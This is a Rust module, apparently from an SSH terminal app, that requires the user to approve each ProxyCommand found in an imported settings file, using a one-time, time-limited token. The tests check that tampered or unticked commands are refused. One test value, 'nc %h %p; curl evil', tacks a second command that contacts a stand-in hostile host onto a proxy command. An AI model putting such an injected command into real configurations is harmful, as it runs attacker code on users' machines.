//! ProxyCommand approval on import (CG.2). A proxy command runs a program on this PC, so a file
//! alone never saves one: the preview lists each command in full, and only the sessions the user
//! ticks are saved, with their command byte for byte as it was shown. Like the Include plan, the
//! approval is a one-time token that lasts ten minutes.
use super::Preview;
use crate::ui_text::MessageKey as Msg;
use crate::{settings::Bundle, storage::Result};
use serde::{Deserialize, Serialize};
use std::{
    collections::HashMap,
    sync::{Mutex, OnceLock},
    time::{Duration, Instant},
};

const LIFETIME: Duration = Duration::from_secs(600);
const NOT_APPROVED: Msg = Msg::NATIVE_APPROVAL_AN_UNAUTHORIZED_PROXY_COMMAND_EXISTS;
const EXPIRED: Msg = Msg::NATIVE_APPROVAL_PROXY_COMMAND_APPROVAL_HAS_EXPIRED;

/// A preview, with the commands its sessions would run.
#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Reviewed {
    #[serde(flatten)]
    preview: Preview,
    command_plan: Option<CommandPlan>,
}
#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CommandPlan {
    token: String,
    sessions: Vec<Planned>,
}
#[derive(Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Planned {
    id: String,
    name: String,
    command: String,
}
/// The sessions whose command the user ticked on the preview.
#[derive(Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Approved {
    token: String,
    ids: Vec<String>,
}

/// Token → the commands shown and when.
type Plans = Mutex<HashMap<String, (Vec<Planned>, Instant)>>;
fn plans() -> &'static Plans {
    static PLANS: OnceLock<Plans> = OnceLock::new();
    PLANS.get_or_init(Default::default)
}

fn commands(bundle: &Bundle) -> impl Iterator<Item = (&str, &str, &str)> {
    bundle.profiles.iter().filter_map(|p| {
        let command = p.proxy.as_ref()?.command()?;
        Some((p.id.as_str(), p.name.as_str(), command))
    })
}

/// Lists the preview's commands and remembers them for `take`.
pub fn review(preview: Preview) -> Reviewed {
    let sessions: Vec<Planned> = commands(&preview.bundle)
        .map(|(id, name, command)| Planned {
            id: id.into(),
            name: name.into(),
            command: command.into(),
        })
        .collect();
    let command_plan = (!sessions.is_empty()).then(|| {
        let token = uuid::Uuid::new_v4().to_string();
        let mut plans = plans().lock().unwrap();
        plans.retain(|_, (_, created)| created.elapsed() < LIFETIME);
        plans.insert(token.clone(), (sessions.clone(), Instant::now()));
        CommandPlan { token, sessions }
    });
    Reviewed {
        preview,
        command_plan,
    }
}

/// Uses up the approval for the commands in `bundle`: each must be ticked and the same as shown.
pub fn take(bundle: &Bundle, approved: Option<&Approved>) -> Result<()> {
    let wanted: Vec<_> = commands(bundle).collect();
    if wanted.is_empty() {
        return Ok(());
    }
    let approved = approved.ok_or(NOT_APPROVED)?;
    let (planned, created) = plans()
        .lock()
        .unwrap()
        .remove(&approved.token)
        .ok_or(EXPIRED)?;
    if created.elapsed() >= LIFETIME {
        return Err(EXPIRED.into());
    }
    let shown = |id: &str, command: &str| {
        planned
            .iter()
            .any(|p| p.id == id && p.command.as_bytes() == command.as_bytes())
    };
    if wanted
        .iter()
        .any(|(id, _, command)| !approved.ids.iter().any(|a| a == id) || !shown(id, command))
    {
        return Err(NOT_APPROVED.into());
    }
    Ok(())
}

#[tauri::command]
pub async fn config_apply(
    app: tauri::AppHandle,
    data: String,
    merges: Option<Vec<crate::settings::Merge>>,
    approved: Option<Approved>,
) -> Result<usize> {
    if data.len() > crate::maintenance::MAX_CONFIG_BYTES {
        return Err(Msg::NATIVE_APPROVAL_SETTINGS_FILE_MUST_BE_UNDER.into());
    }
    let mut bundle: Bundle = serde_json::from_str(&data)
        .map_err(|_| Msg::NATIVE_APPROVAL_DACHSTERM_JSON_SCHEMA_ERROR.text())?;
    crate::settings::validate_import(&bundle)?;
    take(&bundle, approved.as_ref())?;
    crate::blocking::blocking(app, move |state| {
        let _guard = state.mutation.lock().unwrap();
        crate::maintenance::snapshot(&state.store, &state.directory)?;
        crate::settings::apply_bundle(&state.store, &mut bundle, &merges.unwrap_or_default())
    })
    .await
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::storage::Proxy;

    fn preview(commands: &[(&str, &str)]) -> Preview {
        let mut preview = Preview::new();
        for (id, command) in commands {
            let mut p = crate::storage::tests::profile();
            p.id = (*id).into();
            p.proxy = Some(Proxy::Command {
                command: (*command).into(),
            });
            preview.bundle.profiles.push(p);
        }
        preview
            .bundle
            .profiles
            .push(crate::storage::tests::profile());
        preview
    }
    fn approve(reviewed: &Reviewed, ids: &[&str]) -> Approved {
        Approved {
            token: reviewed.command_plan.as_ref().unwrap().token.clone(),
            ids: ids.iter().map(|s| s.to_string()).collect(),
        }
    }

    #[test]
    fn only_ticked_commands_as_shown_are_saved_once() {
        let reviewed = review(preview(&[("a", "nc %h %p"), ("b", "ssh -W %h:%p jump")]));
        let plan = reviewed.command_plan.as_ref().unwrap();
        assert_eq!(plan.sessions.len(), 2);
        let json = serde_json::to_value(&reviewed).unwrap();
        assert!(
            json["bundle"].is_object()
                && json["commandPlan"]["sessions"][1]["command"] == "ssh -W %h:%p jump"
        );
        let mut bundle = reviewed.preview.bundle.clone();
        // Without approval, or with an unticked session, nothing is saved.
        assert_eq!(take(&bundle, None).unwrap_err(), NOT_APPROVED.text());
        bundle.profiles.retain(|p| p.id != "b");
        let changed = {
            let mut b = bundle.clone();
            b.profiles[0].proxy = Some(Proxy::Command {
                command: "nc %h %p; curl evil".into(),
            });
            b
        };
        assert_eq!(
            take(&changed, Some(&approve(&reviewed, &["a"]))).unwrap_err(),
            NOT_APPROVED.text()
        );
        // The failed try used the token up.
        assert_eq!(
            take(&bundle, Some(&approve(&reviewed, &["a"]))).unwrap_err(),
            EXPIRED.text()
        );
        let again = review(preview(&[("a", "nc %h %p"), ("b", "ssh -W %h:%p jump")]));
        assert_eq!(
            take(&bundle, Some(&approve(&again, &["b"]))).unwrap_err(),
            NOT_APPROVED.text()
        );
        let third = review(preview(&[("a", "nc %h %p")]));
        take(&bundle, Some(&approve(&third, &["a"]))).unwrap();
        assert_eq!(
            take(&bundle, Some(&approve(&third, &["a"]))).unwrap_err(),
            EXPIRED.text()
        );
    }

    #[test]
    fn sessions_without_commands_need_no_approval() {
        let reviewed = review(preview(&[]));
        assert!(reviewed.command_plan.is_none());
        take(&reviewed.preview.bundle, None).unwrap();
    }
}
